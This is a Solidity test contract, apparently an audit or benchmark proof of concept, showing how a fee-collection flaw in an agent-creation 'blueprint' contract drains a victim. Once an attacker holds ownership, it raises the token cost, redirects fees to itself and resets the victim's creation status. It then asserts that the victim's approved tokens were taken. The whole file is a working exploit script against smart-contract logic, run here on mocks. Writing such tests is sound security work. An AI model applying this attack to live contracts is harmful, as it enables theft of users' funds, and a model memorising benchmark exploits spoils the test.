// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_9004_L11_r2 is ExhibitHarness {
    address internal victim = address(0xB0B);
    address internal attacker = address(0xA77AC);
    MockERC721 internal nft;
    uint256 internal constant COST = 100e18;
    bytes32 internal constant PROJ_FREE = bytes32(uint256(0x1111));
    bytes32 internal constant PROJ_PAID = bytes32(uint256(0x2222));
    uint256 internal victimBalBefore;

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_mistake", 1);

        _setup();

        blueprint.transferOwnership(attacker);

        vm.startPrank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setFeeCollectionWalletAddress(attacker);
        vm.stopPrank();

        _freePath();

        vm.prank(attacker);
        blueprint.resetAgentCreationStatus(victim, 1);

        _paidPath();

        uint256 attackerGain = mockToken.balanceOf(attacker);
        uint256 victimLoss = victimBalBefore - mockToken.balanceOf(victim);
        _impact("victim_loss", victimLoss);
        _impact("attacker_gain", attackerGain);

        assertEq(attackerGain, COST, "attacker did not receive inflated cost");
        assertEq(victimLoss, COST, "victim not drained");
        assertEq(mockToken.balanceOf(victim), victimBalBefore - COST, "victim balance mismatch");
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addWhitelistAddress(victim);

        nft.mint(victim, 1);
        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        victimBalBefore = mockToken.balanceOf(victim);
    }

    function _freePath() private {
        vm.prank(victim);
        blueprint.createAgentWithWhitelistUsers(PROJ_FREE, "proposal", address(0), "server", 1);
        assertEq(mockToken.balanceOf(victim), victimBalBefore, "free path charged");
    }

    function _paidPath() private {
        vm.prank(victim);
        blueprint.createAgentWithToken(PROJ_PAID, "proposal2", address(0), "server2", address(mockToken));
    }
}
